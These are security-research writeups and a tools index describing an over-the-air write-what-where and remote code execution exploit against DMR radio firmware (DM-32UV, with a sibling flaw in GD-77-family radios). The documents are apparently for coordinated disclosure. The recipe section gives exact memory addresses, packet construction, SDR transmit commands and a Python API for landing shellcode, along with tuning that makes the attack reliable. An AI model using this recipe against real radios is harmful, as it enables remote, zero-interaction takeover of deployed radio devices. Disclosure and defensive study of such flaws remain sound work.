<a id="doc-framereassembler-tools-readme-md"></a>
## FrameReassembler/tools/README.md

<a id="doc-framereassembler-tools-readme-md--frame-reassembler--tools-sorted-by-sdr-target"></a>
### Frame Reassembler — tools (sorted by SDR target)

- **`both/`** — scripts with a `--radio {bladerf,hackrf}` selector (either SDR):
  - `tx_crash.py` — the main bug #2 write / PoC driver (proven `retries=4 + reps=2` recipe; `--radio` default bladerf).
  - `bug2_regwrite.py` — register-write via OTA (`--tx bladerf` for TX; also does HackRF RX capture).
  - `bug2_rx2tx.py` — RX→unsolicited-TX pivot (drives TX through `tx_crash`).
- **`bladerf/`** — scripts hardcoded to a **bladeRF** OTA shot:
  - `clean_stock_led_rce.py` — fully-OTA, blind LED-RCE on clean-stock Radio B (no debuglink).
  - `run_rf_rce.py` — OTA LED-RCE delivery (bladeRF).
- **`debuglink/`** — serial poke/peek, **no SDR** (over the UART debuglink, not RF):
  - `led_rce.py` — install/toggle the tick-hook LED stub via `live.py` (`on` / `off` / `blip`).
- **`payloads/`** — radio-side CK803S machine code (SDR-agnostic; delivered by the scripts above):
  - `ledmix` / `ledtick` / `txburst` — `.S` source + assembled `.bin` (the LED-RCE stubs).
- **`lib/`** — SDR-agnostic shared modules (imported): `dm32_aprs.py`, `dmr_coding.py`,
  `fire_corrected.py`, and `live.py` (the debuglink client).

> These are reference copies. Scripts import siblings by flat/absolute path; run them from the original
> research tree (`~/Documents/dm32_mi_research`) or fix up `PYTHONPATH` to include `lib/`. `led_rce.py`
> has a hardcoded `stockdbg` path to a scratchpad — point it at `lib/live.py` if you run it from here.


---

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md"></a>
## FrameReassembler/writeups/DM32_BUG2_RF_WRITE_RECIPE.md

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--dm-32uv-bug-2--proven-ota-write-what-where-recipe-stock-032"></a>
### DM-32UV bug #2 — proven OTA write-what-where recipe (stock .032)

> **2026-12-07 update:** the complete [four-PoC suite](RFProofs/README.md) uses a CRC-fixed, self-completing 83-block message with `retries=0` and one replay. It proves CPS flag, LCD draw, bounded TX, and sustained hotmike with decoded return audio. The retry/double-write observations below are historical results for their particular packet constructions, not requirements for the new method.

Authorized coordinated-disclosure research on the owner's own DM-32UV. **Conducted / attenuated RF only**
(bladeRF TX1 → 2× 40 dB = 80 dB → radio antenna). This documents the **exact, reproduced-working** recipe for
landing an attacker-chosen value at an attacker-chosen RAM address, delivered entirely in a received DMR data
packet, verified live via the injected debuglink peek oracle.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--status-www-re-walked-in-the-act--writer-task-identified-2026-12-03"></a>
#### Status: WWW re-walked in the act + writer task identified (2026-12-03)
Re-proved the raw write-what-where on live Radio A (build c5e2572a) with the dbg2 freeze-watch. Four `screen`
shots (`--retries 4 --reps 2 --gain 45`, dst=123), each to a fresh dead-BSS target verified zero beforehand and
never poked (RF-only): `WWPROOF2`→0x43100 (V=0x70C8), `2NDPROOF`→0x43200 (V=0x71C8), `3RDPROOF`→0x43300
(V=0x72C8), `4THPROOF`→0x43400 (V=0x73C8) — each read back byte-exact, every other target left zero. **The
"where" is a byte-exact linear function of V** (+0x100 address = +0x100 V) and always equals
`STRUCT(0x3bfd4)+0x5A+(V+10)` — no collateral. **In the act:** `watch set <tgt> 8 --mode freeze` logged the
target going `00000000 → <flag bytes>` and halted the CPU on the change; `--crit` sampling caught the writer
in task context = **TCB 0x33f70 "sysint" prio 17** (int nesting 0), with XIP `.text` return addresses
(`0x0300c518`/`0x0300c85a`) on its stack — i.e. **the reassembler runs in the "sysint" task**, and that is the
task that performs the arbitrary write. (`--tick` sampling catches the Idle task instead: the memcpy finishes
before the next tick samples. The dbg2 watch is a software watchpoint at tick/crit boundaries, not a HW data
breakpoint, so it proves the bytes landed + froze on the change, not the exact store PC. Each freeze → `reset`,
both recovered clean.) See `memory_notes/dm32-live-injection-findings.md` (2026-12-03 block).

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--status-confirmed--full-pure-rf-rce-end-to-end-2026-12-01"></a>
#### Status: CONFIRMED + full pure-RF RCE end-to-end (2026-12-01)
**End-to-end, nothing debuglink-staged:** RF shot A wrote a 56-byte LED shellcode stub → `0x43000` (landed
in 1 tx with `reps=2`); RF shot B wrote the µC/OS tick-hook ptr `0x423ec = 0x43000` (1 tx). The firmware then
executed our code every tick (counter `2178→3540`, ~1360 runs in 6.5 s) and **alternated the radio's red/green
LED**, operator-visible — all delivered in received DMR packets. The debuglink only peeked + restored. Orchestrator:
`scratchpad/run_rf_rce.py`. This is the capstone: received packet → arbitrary write → code execution on stock silicon.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--status-serial-flag-oracle-proven--self-completing-frame--the-reliability-fix-2026-12-02"></a>
#### Status: SERIAL-FLAG ORACLE PROVEN + self-completing frame = the reliability fix (2026-12-02)
**Serial oracle works end-to-end:** the `flag_uart` payload was delivered over bladeRF (nothing debuglink-staged
for the exploit), executed on the radio, and emitted `P0wn3d-DM32\r\n` out **UART0 (the CPS serial port)** —
received by a plain serial client in **1.5 s**. On the tooled radio UART0 *is* the debuglink port, so the flag
came out that line; the debuglink was used only to arm-verify + disarm. This is exactly the oracle a clean-stock
radio (no debuglink) uses. Working tool: `exploit/sc_flag_oracle.py`.

**The self-completing frame (`retries=0`) is the real reliability fix — and it corrects the `retries=4` advice
below for larger payloads.** The 56-byte LED stub lands fine under `retries=4, reps=2`, but the **94-byte flag
payload FAILED under `retries=4`** (counter read the normal running value `0x352`, not `V`; the payload landed
sequentially in the buffer, not at the target). Root cause: a longer payload → longer frame → the selective-retry
copies **over-send and re-land block 81 after the running offset has already passed 810, overwriting the hijacked
counter** (the same "`retries=8` over-sends" failure, reached at `retries=4` once the frame is long enough). The
fix is to **remove the retry race, not raise the SNR**: declare `NB = exactly the blocks sent` and use
`retries=0`, so block 81→82 fire **once, in order**, in a single self-completing pass. Build it through the proven
PHY with `T.build_iq(short_content, 123, retries=0, upto=None)` (short content = header + `V`@810 + payload@820,
no 1266-byte over-declaration). CRC-9 drops any corrupt block, and with no retries a dropped earlier block just
leaves the counter *short* of 810 (harmless) instead of wild-writing — so `retries=0` is both **more reliable for
large payloads AND crash-safe**. Lands in 1–2 reps on bladeRF; this is also the intended fix for HackRF (the
marginality was the race, not the link — see corrected HackRF note below).

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--️-the-radio-must-be-in-digital-dmr-mode"></a>
#### ⚠️ The radio MUST be in DIGITAL (DMR) mode
A DMR data packet is **silently ignored** on an analog/FM channel — STRUCT never populates, no S-meter movement,
every SDR/frame fails identically. This cost ~1 h of chasing phantom RF-path bugs on 2026-12-02. **Before any
shot, confirm the target channel is digital** (channel 8 / 145.525 / DMR here), not just powered on. A battery
pull can leave the radio on a different channel/mode. If STRUCT stays all-zero after a clean TX (bladeRF-cli
`rc=0`), suspect analog mode or RF not reaching the radio **before** suspecting the frame.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--status-confirmed-on-real-silicon-2026-12-01"></a>
#### Status: CONFIRMED on real silicon (2026-12-01)
- `PWNDBUG2` (8 B) written to `0x43100` — watched go `0 → PWNDBUG2` via debuglink. ✅ reproduced twice.
- 34-byte beacon shellcode written intact to `0x43000`. ✅
- The write is the pivot used to achieve code execution (point a called fn-ptr at the written code) — see
  `DM32_032_LIVE_TARGET_MAP.md` / memory `dm32-live-injection-findings`.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--the-bug"></a>
#### The bug
**Burst reassembler @ `0x03024fd8`** (CWE-787/123). A confirmed, rate-1/2 DMR data packet is reassembled into
a struct in IRAM. **Block 81's 10-byte payload lands exactly on the reassembler's running-offset counter**
(it sits inside the block-writable region), hijacking it; the next block (82) is then written at
`buffer_base + counter`, i.e. an **arbitrary address with attacker bytes**. No MMU / no NX / no canary.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--key-addresses-this-032-image"></a>
#### Key addresses (this .032 image)
| Thing | Address | Note |
|---|---|---|
| Reassembler STRUCT base | `0x0003bfd4` | `fire_corrected.STRUCT` |
| Reassembly data buffer | `STRUCT+0x5a = 0x0003c02e` | received payload reassembles here |
| Hijacked running-offset counter | `STRUCT+0x384 = 0x0003c358` | block 81 overwrites this |
| Reassembler fn | `0x03024fd8` | [RE] |

**Counter value to aim the write:** `V = (target_addr − STRUCT − 0x5a − 10) & 0xFFFFFFFF`
(the `−10` compensates a `LEN=10` bump applied right after block 81, so block 82's net write lands at
`target_addr`). Example: `V_for(0x43100) = 0x70C8`.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--the-packet"></a>
#### The packet
- **Block 81** (buffer offset 810, = counter @ offset 900 after the +90 base) = `V` (4 B LE) + zeros.
- **Block 82..** = the attacker payload (the bytes to write at `target_addr`, contiguous; each further block
  writes the next 10 bytes at `target+10, target+20, …`).
- Frame: `NB = 127` blocks declared; only blocks `0..(82+ceil(len/10)-1)` are needed, so each copy is
  **truncated** after the payload blocks (the write fires at block 82; completion is not required).
- **Modulation / framing (empirically required for a real DM-32 to reassemble):** confirmed-retry bursts +
  **288-sym preamble** + **156-sym TDMA gaps** + `fire_corrected.devs_to_iq_c4fm` (C4FM, RRC α=0.2, integer
  **sps=417, fs=2_001_600**) + **+1750 Hz** carrier offset, **MS/DMO** sync.
- **Addressing:** **private call, dst = 123** (this radio's DMR ID), **145.525 MHz, CC1, TS1**, radio on the
  normal home screen with DMR data receive active.
- **bladeRF:** `tx config file=… format=bin` (**`format=bin`**, NOT `sc16q11` — the latter silently emits
  nothing), **gain 45** into the 80 dB pad. FPGA must be loaded (see skill `bladerf-fpga`).

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md---the-critical-parameter-retries4-reps2"></a>
#### ⭐ THE CRITICAL PARAMETER: `retries=4, reps=2`
The single thing that separates landing from not-landing:

- **`reps=2`** — transmit the **whole frame twice**. **REQUIRED.** With `reps=1` the write does **not** land:
  the confirmed-retry copies within a single pass re-send blocks that **overwrite the hijacked counter**
  (`0x3c358` reads the normal running value `0x33e`, not `V`), so block 82 writes to the wrong place. Two full
  passes give the reassembler a clean second attempt in which block 81→block 82 fire in order, counter intact.
- **`retries=4`** — confirmed selective-retry copies per pass. `retries=0` is **too few** (blocks drop, the
  counter is never even set → stays 0); very high (`retries=8`) **over-sends** and overwrites the hijack.
  `retries=4` is the proven middle.
- Net proven combo: **`--retries 4 --reps 2`**, `gain 45`, `dst 123`.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--hackrf-cheaper-sdr--corrected-root-cause-2026-12-02"></a>
#### HackRF (cheaper SDR) — CORRECTED root cause (2026-12-02)
The write **also lands over a HackRF**, so a bladeRF is not required. Two earlier claims here were **WRONG** and
are corrected:
1. ~~"cu8 amp 0.9 clips the 8-bit path."~~ **MISDIAGNOSIS.** The modulator output is `exp(1j·φ)` — a
   **constant-envelope** signal, |iq|≡1, so it **cannot clip** in cu8 at amp ≤ 1.0. An oracle-measured amp×txvga
   sweep showed **amp 0.5 → 80/80 blocks at every txvga**, while amp 0.95 fell apart (18–29/80). So higher digital
   amplitude is *worse*, but the mechanism is **analog overdrive** (digital level drives the TX mixer; into an
   80 dB pad we have huge margin, so max drive = distortion), not digital clipping. **Keep amp ≈ 0.5**; if you
   must tune, lower the analog `txvga`, don't raise digital amp.
2. ~~"HackRF's weak clock/8-bit fidelity makes the hijack marginal → need retries≈10-12, reps≈3-5."~~ **WRONG
   direction.** The link isn't the bottleneck (80/80 at amp 0.5). The marginality was the **confirmed-retry
   counter race** (see the self-completing-frame status block above). **More redundancy makes it WORSE** (more
   retry copies over-write the hijacked counter → wild write → the lockups we saw). **The fix is `retries=0` +
   a self-completing short NB frame**, identical for both SDRs. With that, HackRF is expected to be as reliable
   as bladeRF — same recipe, no SDR-specific redundancy. (Fire path: `hackrf_transfer -t f.cu8 -f 145525000
   -s 2001600 -a 1 -x 47`; the `-x`/`-a` are the analog knobs to back off if needed.)
- **No-timeout stuck reassembler:** a partial (non-landing) frame leaves the reassembler frozen (counter
  reads a stale value, ignores new packets) with no timeout. For instrumented tuning, reset it over the
  debuglink by zeroing the struct `0x3bfd4..0x3c380` between attempts. In a real (no-debuglink) HackRF
  attack, a **landing** shot self-clears the reassembly (so two landing shots chain) — but a miss sticks it
  until a reboot, which is why high per-shot redundancy matters.
- Oracle note: Radio A (bladeRF, debuglink, ID 123) is the instrumented unit; Radio B (HackRF, ID 1) is clean
  stock with no oracle. See skill `dm32-bench-radios`.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--debuglink-shim-does-not-shift-any-addressing"></a>
#### Debuglink shim does NOT shift any addressing
The injected debuglink (blob @ flash 0xe1080 + the 4-byte `bsr` retarget @ 0xc0a26) **moves nothing in RAM**:
the blob sits in free flash *above* the IRAM-copy region (`LOAD_SRC 0xc07d8..0xdf804`) so it is never copied
to RAM, and the `bsr` is an in-place 4-byte edit. Diffing the IRAM-copy region of the patched vs clean app
images differs by **exactly the 3 `bsr` bytes at IRAM 0x1024e** — nothing else. So every exploit address
(`0x43000`, `0x423ec`, `0x3bfd4`, `0x3c358`) is **byte-identical on clean stock and on the debuglink image**;
no recalculation is ever needed between them.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--oracle-for-a-radio-with-no-debuglink-serial-flag-payload"></a>
#### Oracle for a radio with NO debuglink: serial FLAG payload
A clean-stock radio has no debuglink to peek, so to confirm code-exec without an operator watching the LED,
use the **flag_uart** payload (`exploit/stubs/flag_uart.S`, selectable via `dm32_led_exploit.py --payload flag`):
it emits `P0wn3d-DM32\r\n` out **UART0 (0x14030000, the CPS serial port)** every 256 ticks, using the proven
`putb` pattern (wait `LSR&0x40`, write `UDAT`). Receive it on that radio's CPS serial port with
`exploit/flag_recv.py <port>` — a marker arriving = our RF-delivered code is running. (Note: on the *tooled*
radio UART0 is the debuglink itself, so the flag payload is for the clean-stock radio; use the debuglink peek
oracle on the tooled one.)

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--reproduce-it"></a>
#### Reproduce it
**CLI (the exact command that landed `PWNDBUG2`):**
```
cd /path/to/dm32_mi_research/hackrf/dmr_tx
python3 tx_crash.py screen --target 0x43100 --text PWNDBUG2 --radio bladerf --dst 123 --retries 4 --reps 2
```
**Python API (arbitrary bytes, e.g. shellcode):**
```python
import tx_crash as T          # from hackrf/dmr_tx
content, V, upto = T.screen_content(TARGET_ADDR, PAYLOAD_BYTES)   # block81=V, block82..=payload
iq, fs, meta, nb = T.build_iq(content, 123, retries=4, upto=upto) # dst=123, retries=4
T.tx_frame(iq, fs, "bladerf", 145_525_000, 45, 2, "tag")          # gain=45, reps=2  <-- reps=2!
```
A 10-byte block is the minimum write granularity; to set a 4-byte pointer without disturbing its neighbors,
craft block 82 to re-write the adjacent bytes with their current values (see `run_rf_rce.py` hook write,
which preserves `0x423f4`).

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--oracle--verification"></a>
#### Oracle / verification
This radio runs the injected debuglink (UART0 = `/dev/cu.usbserial-83420`), so peek the target after the shot:
`live.peek(target, n)` → the written bytes. (On a stock radio with no debuglink, the oracle is the screen/
reboot — far weaker.) The reassembler **data buffer `0x3c02e` updating** confirms reception even when a write
doesn't land; the **counter `0x3c358`** should read `V` (not the normal running value) when the hijack fires.

<a id="doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md--pitfalls-seen-so-they-arent-re-hit"></a>
#### Pitfalls seen (so they aren't re-hit)
- **Radio in ANALOG mode → zero reception, silently** (no STRUCT, no S-meter). Cost ~1 h on 2026-12-02. Confirm
  the channel is **digital/DMR** before shooting; a battery pull can change the channel/mode.
- **`retries=4` fails for LARGER payloads** (e.g. the 94 B flag): the frame gets long enough that retry copies
  over-send and overwrite the hijacked counter. Use the **self-completing `retries=0`** frame for anything past
  ~a few payload blocks (works for the small LED stub too). `retries=0` with the OLD full-NB=127 content *does*
  drop blocks / never set the counter — the fix is `retries=0` **with a short self-completing NB** (see status).
- `reps=1` (with retries) → hijack overwritten, write fails.
- `format=sc16q11` → bladeRF emits nothing silently (use `format=bin`).
- bladeRF FPGA not loaded → emits nothing silently (skill `bladerf-fpga`).
- **Don't hand-roll the frame builder** — use the proven `T.build_iq` PHY. A custom `devs_to_iq_c4fm` reassembly
  (my `dm32_led_exploit.py`) silently failed to land; the committed `tx_crash.build_iq` path is the known-good one.
- **A 56 B "benign" payload with `0x42` filler at offset 810 is NOT benign** — it overwrites the counter with
  `0x42424242` → wild write → lockup. Any test frame must put a *valid* `V` at 810 (or never send block 81).
- Reassembler has **no timeout**: a truncated packet leaves it waiting for the full 127 blocks, but it still
  processes/overwrites its buffer on new packets — so it does **not** need a reboot between shots; it just
  needs the `reps=2` recipe so the hijack survives.
- Radio DMR ID is **123** here (an older note said `1`; the confirmed value from dsd-fme is **123**).


---

<a id="doc-framereassembler-writeups-iq-decode-md"></a>
## FrameReassembler/writeups/IQ_DECODE.md

<a id="doc-framereassembler-writeups-iq-decode-md--decoding-the-standalone-replay-waveform-txsc16q11--and-reversing-rceflag-to-its-iq-samples"></a>
### Decoding the standalone replay waveform (`tx.sc16q11`) — and reversing `RCEFLAG` to its IQ samples

This documents the self-contained replay package's **8.94-second IQ waveform** end to end: the RF
container, the DMR on-air framing, the bug #2 reassembler write-what-where geometry it carries, the
resident CPS-flag payload it installs, and a full receiver that **reverses the literal `RCEFLAG` bytes
back to the exact burst / symbols / IQ samples / file-byte offsets** they are transmitted in.

All numbers below were recovered from the IQ bytes themselves (demodulate → matched-filter → deframe →
BPTC-decode → reassemble), independently cross-checked against the package's `plan.json`. Authorized
research on the author's own radios; conducted / attenuated RF only.

---

<a id="doc-framereassembler-writeups-iq-decode-md--1-the-rf-container-verified-from-the-samples"></a>
#### 1. The RF container (verified from the samples)

| property | value |
|---|---|
| format | `sc16q11` — interleaved `int16` I/Q, little-endian, Q11 scaling |
| size | 71,577,216 bytes = **17,894,304 complex samples** |
| sample rate | 2,001,600 Hz → **8.94 s** |
| modulation | continuous **constant-envelope 4-FSK (C4FM)**, σ/µ of the envelope ≈ 0.000 |
| amplitude | 0.900 of full-scale (|I|,|Q| ≤ 1842) |
| carrier offset | ≈ **+1.87 kHz** (intentional; recipe nominal +1750 Hz) |
| deviations | the four C4FM levels ≈ **±1944 / ±648 Hz** |
| SHA-256 | `831aa64dc979e5ae0b965e89297a8d61de7d175430b9d751b37151f8c6008db2` |

The TDMA structure is **not** amplitude-gated — the carrier stays up through the gaps, so burst
boundaries are found by symbol framing, not by envelope.

<a id="doc-framereassembler-writeups-iq-decode-md--2-on-air-dmr-framing-demodulated"></a>
#### 2. On-air DMR framing (demodulated)

- 42,912 symbols at 4800 sym/s (417 samples/symbol, exact).
- **288-symbol preamble**, then bursts on a **288-symbol (60 ms) TDMA cadence** (one active DMR burst +
  the idle slot). The **MS-sourced data sync** recurs every 288 symbols.
- **148 bursts**, every one passing its **BPTC(196,96) syndrome** after an RX root-raised-cosine matched
  filter (TX-RRC × RX-RRC = raised cosine ⇒ ISI-free): the decode is exact, not approximate.
- Burst type sequence: **64× `1/2_DATA` (acquisition) + 1× `DATA_HEAD` + 83× `1/2_DATA`** — identical to
  `plan.json`'s `frame_kinds`.
- Frame: `retries:0`, `declared_blocks:83`, `copies:1` — the **self-completing short-NB frame** (no
  confirmed-retry race to re-land block 81 and clobber the hijacked counter).

Each data burst is the standard 264-bit layout `98 | slot[0:10] | 48 sync | slot[10:20] | 98`; the two
98-bit halves are de-interleaved (`INDEX_181`) and Hamming-decoded to the 12-byte block, of which the
first 2 bytes (DBSN + CRC-9) are stripped, leaving **10 payload bytes per block**.

<a id="doc-framereassembler-writeups-iq-decode-md--3-the-write-what-where-geometry-cross-checked-to-the-reassembler-model"></a>
#### 3. The write-what-where geometry (cross-checked to the reassembler model)

Reassembling the 83 blocks' payloads yields the 830-byte image the firmware writes starting at the
reassembly buffer `0x3c02e` (= `STRUCT 0x3bfd4 + 0x5A`):

| step | value |
|---|---|
| buffer base | `0x3c02e` (prefix fills contiguously from here) |
| counter address | `0x3c358` — exactly **buffer + 810 = 81 blocks** later |
| block 81 (counter block) | writes `V = 0x63C4 = 25540` onto the counter |
| block 82 (redirected write) | 10 bytes → **target `0x423FC`** (the µC/OS **idle-task hook**), value `0x0003C040` |
| arithmetic | `target = buffer + V + 10 → 0x3c02e + 25540 + 10 = 0x423FC` ✓ (`V = target − STRUCT − 0x5A − 10`) |

Note the target is the **idle hook `0x423FC`**, a sibling of the tick hook `0x423ec` used elsewhere in
this repo.

<a id="doc-framereassembler-writeups-iq-decode-md--4-the-resident-payload-it-installs"></a>
#### 4. The resident payload it installs

Block 82 points the idle hook at a staged installer, which bootstraps a resident CPS-flag RCE:

| slot | address | role |
|---|---|---|
| staged installer | `0x3C040` (inside the RX buffer) | 146 B, entered via the idle hook |
| resident payload | `0x43000` (dead BSS) | 264 B: 66 B LED stub + 102 B CPS wrapper |
| CPS wrapper | `0x43080` | answers the CPS query |
| hooked CPS-TX fn-ptr | `0x18000A88` (modem AHB SRAM) | the dispatch slot it hijacks on the serial path |
| original CPS-TX | `0x0302B2E8` (flash) | chained-to, so normal CPS still works |
| flag / scratch | `0x43100`, counters `0x43200+` | state |

Net effect: after the shot, a CPS `PSEARCH` over serial is answered with `\x06RCEFLAG` instead of the
stock `\x06DP570UV`.

<a id="doc-framereassembler-writeups-iq-decode-md--5-reversing-rceflag-all-the-way-to-the-iq-samples"></a>
#### 5. Reversing `RCEFLAG` all the way to the IQ samples

The reassembled staged blob places `\x06RCEFLAG` at its tail:

```
reassembled buffer offset 420:  00 06 52 43 45 46 4c 41 47 00 00
                                    \x06  R  C  E  F  L  A  G
```

- `52 43 45 46 4c 41 47` = **buffer offset 421 → address `0x3c1d3`**.
- Carried entirely by **message block #42** (decoded burst index 107 = the 108th data burst), whose own
  BPTC syndrome passes — so the recovered bytes are exact.

| | value |
|---|---|
| on-air burst | message block 42, **symbols 31104–31235** (132 symbols) |
| start time | ≈ **6.48 s** into the transmission |
| IQ samples | **12,970,368 – 13,025,412** |
| **file byte offsets** | **≈ 51,881,472 – 52,101,648** (of 71,577,216) |

**The bytes are not contiguous samples.** Because each block is FEC-coded **BPTC(196,96)** and then
**interleaved (`INDEX_181`)**, the 56 bits of `RCEFLAG` are scattered across *all 132 symbols* of that
single burst — e.g. the 8 bits of `'R'` land on 8 different symbols spanning symbols 31104…31229, each
symbol = 417 IQ samples = 1,668 file bytes. So the flag localizes to **one burst** (that ~220 KB region
of the file, ~6.48 s in), and the de-interleave + Hamming decode is what re-gathers the bytes. You
cannot point at 7 adjacent samples and read "RCEFLAG" — that is the whole point of the channel coding.

<a id="doc-framereassembler-writeups-iq-decode-md--6-proof-it-fires-out-of-band-oracle"></a>
#### 6. Proof it fires (out-of-band oracle)

The package's hardware logs show the real run on a pristine stock radio: `PROGRAM → 06` (reset ACK) →
the 8.94 s waveform transmitted (`rc=0`) → `PSEARCH → 06 52 43 45 46 4c 41 47` (`\x06RCEFLAG`,
`result: executed`). The reassembler WWW → idle-hook pivot → resident CPS hook, observed end to end.

> `plan.json`'s own `"evidence": "offline packet geometry; not a receiver execution result"` means that
> file only declares the intended byte geometry; the execution proof is the separate serial logs, which
> show the flag. The two agree, and the decode here confirms the geometry is what is actually on the air.

<a id="doc-framereassembler-writeups-iq-decode-md--7-reproducing-this-decode"></a>
#### 7. Reproducing this decode

Treating the file as little-endian `int16` I/Q at `fs = 2,001,600`:

1. Instantaneous frequency `f[n] = angle(x[n+1] · conj(x[n])) · fs/2π`; subtract its mean (carrier
   offset ≈ +1.87 kHz).
2. RX matched filter: convolve with a root-raised-cosine (α = 0.2, 417 sps, span 8), the same pulse as
   the TX, so the cascade is ISI-free.
3. Sample at the max-variance phase (417-sample symbol spacing) → per-symbol deviations; slice into the
   four C4FM levels.
4. Correlate the MS data-sync (`D5 D7 F7 7F D7 57`) to lock the 288-symbol grid; each burst start = sync
   start − 54 symbols.
5. Per burst: 264 bits → `[0:98] + [166:264]` → de-interleave (`INDEX_181`) + Hamming → 12 bytes (verify
   the BPTC syndrome) → strip 2 → 10 payload bytes.
6. Concatenate the 83 post-`DATA_HEAD` blocks → the reassembled buffer; search for `52 43 45 46 4c 41 47`.
7. Map a flag byte back: its payload offset → message block → the 8 systematic input bits → their
   `INDEX_181` positions in the burst → symbol indices → `sample = symbol·417 (+ timing phase)` →
   `file byte = sample · 4`.

The coding primitives (`bptc_encode`/`bptc_decode`, `INDEX_181`, the sync words, the dibit→deviation
map) are in [`../tools/lib/dmr_coding.py`](FrameReassembler/tools/lib/dmr_coding.py); the TX pulse shaping is in
[`../tools/lib/fire_corrected.py`](FrameReassembler/tools/lib/fire_corrected.py).


---

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md"></a>
## FrameReassembler/writeups/ONEPAGER_DMR_REASSEMBLER_WWW.md

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--dmr-data-block-reassembler--over-the-air-write-what-where"></a>
### DMR Data-Block Reassembler — Over-the-Air Write-What-Where

**Platform:** NXP **MK22FN512** (ARM Cortex-M4F) + **HR-C6000** baseband — OpenGD77-lineage stock firmware
**Affected (binary-confirmed):** Baofeng/Radioddity **GD-77, GD-77S, RD-5R, DM-1801 / BF-1801 / BF-860** —
*all archived firmware versions* • **TYT MD-760 / MD-750** = GD-77 / GD-77S (alias, pending own-image confirm)
**Class:** CWE-787 / CWE-120 / CWE-123 (unbounded reassembly → linear overflow → arbitrary write)
**Trigger:** a received DMR data transmission. **No pairing, no user interaction** — the radio only has to be
monitoring the channel. **Evidence tags:** write primitive = **[RE]** binary-proven (+ OpenGD77 source);
full RCE on MK22 = **[REASONED]** from primitives; live crash on the *sibling* CK803S DM-32 = **[SILICON]/[QEMU]**.

---

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--tldr"></a>
#### TL;DR
The firmware reassembles a multi-block DMR data message into one fixed 402-byte buffer by **accumulating a byte
counter that is never checked against the buffer size**. Each received block is `memcpy`'d to
`buffer + counter`, then `counter += blocksize`. Send enough blocks and the copy destination marches off the end
of the buffer, over the counter itself, and into adjacent SRAM — **attacker-chosen location, attacker-supplied
bytes**. On this SoC (no NX, no ASLR, no stack canary, unified von-Neumann memory) that write primitive converts
to control-flow hijack by clobbering a function pointer, an RTOS task structure, or the SRAM-relocated interrupt
vector table.

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--vulnerable-function-pseudocode--reconstructed-from-the-thumb-2-copy-site"></a>
#### Vulnerable function (pseudocode — reconstructed from the Thumb-2 copy site)
```c
// reassembler struct R (global in SRAM). Confirmed field offsets:
//   R[0x3B]  = blocksize   (length of THIS data block; from the DMR data header)
//   R[0x5A]  = reassembly buffer, 402 bytes, spanning [0x5A, 0x1EC)
//   R[0x1F4] = counter      (u32, total bytes reassembled so far)

void on_dmr_data_block(uint8_t *rx_block) {
    uint8_t  len     = R[0x3B];              // attacker-influenced block length
    uint32_t counter = *(uint32_t*)&R[0x1F4];// running offset, NEVER bounded
    uint8_t *dst     = &R[0x5A] + counter;   // dest = buf + counter   <-- no range check

    memcpy(dst, rx_block, len);              // (1) OOB WRITE once counter > ~402

    counter += len;                          // (2) UNBOUNDED accumulate
    *(uint32_t*)&R[0x1F4] = counter;         //     stored back, still no clamp
    // ... state-machine type dispatch (cmp #8 / #0xA) follows — NOT a bound check
}
```
Exact copy sites (decrypted images): RD-5R `0x3a5ca` • DM-1801 V2.1.9 `0x3a26e` • BF-1801 V2.2.5 `0x3c2e3` •
BF-1801 V2.2.8 `0x3c4e3` • BF-860 V3.2.4 `0x3c0cb`. The idiom is byte-identical across all of them:
`ldrb [,#0x3B] → ldr [,#0x1F4] → +base → addw #0x5A → bl copy → += len → str [,#0x1F4]` with **no `cmp`/`b.hs`
guard** on `counter` before either the copy or the increment.

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--the-bug-class"></a>
#### The bug class
A **reassembly / fragmentation-offset overflow**: a protocol delivers a large object in fixed-size fragments,
the receiver stitches them into a buffer using a *running offset it trusts the sender to keep in range*. Because
the offset is derived from how many blocks you send (not clamped to the buffer), the receiver gives you a linear
write whose **position** you pick (number of blocks) and whose **contents** you pick (block payload). That is the
textbook shape of a write-what-where (CWE-123) built on an out-of-bounds write (CWE-787). It is the same class as
the DM-32's bug#2 on entirely different silicon (C-SKY CK803S + HR-C7000) — two codebases, one mistake.

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--memory-corruption-what-the-write-looks-like"></a>
#### Memory corruption (what the write looks like)
```
 HR-C6000 reassembler struct R  —  global in SRAM (MK22: 0x1FFF_0000 / 0x2000_0000 range)
 +0x3B  blocksize  ◄── length of each received DMR data block     (attacker-influenced)
 +0x5A ┌───────────────────────────────────────────────┐
       │   reassembly buffer   402 bytes   [0x5A , 0x1EC)│
 +0x1EC└───────────────────────────────────────────────┘
 +0x1F4  counter (u32) = Σ blocksize   ◄── NEVER clamped (right past buffer)

     dst = &R[0x5A] + counter ;  memcpy(dst, rx_block, blocksize)

 Normal  (counter < 402):
   +0x5A        dst=+0x5A+counter                         +0x1EC
   ▓▓▓▓▓▓▓▓▓▓▓▓▓▒▒▒▒▒▒▒░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░
   └ already in ┘└ this ┘                                 (in-bounds)
                   block

 Overflow (keep transmitting blocks; counter climbs past 402):
   +0x5A ................... +0x1EC +0x1F4   ADJACENT SRAM ─────────▶
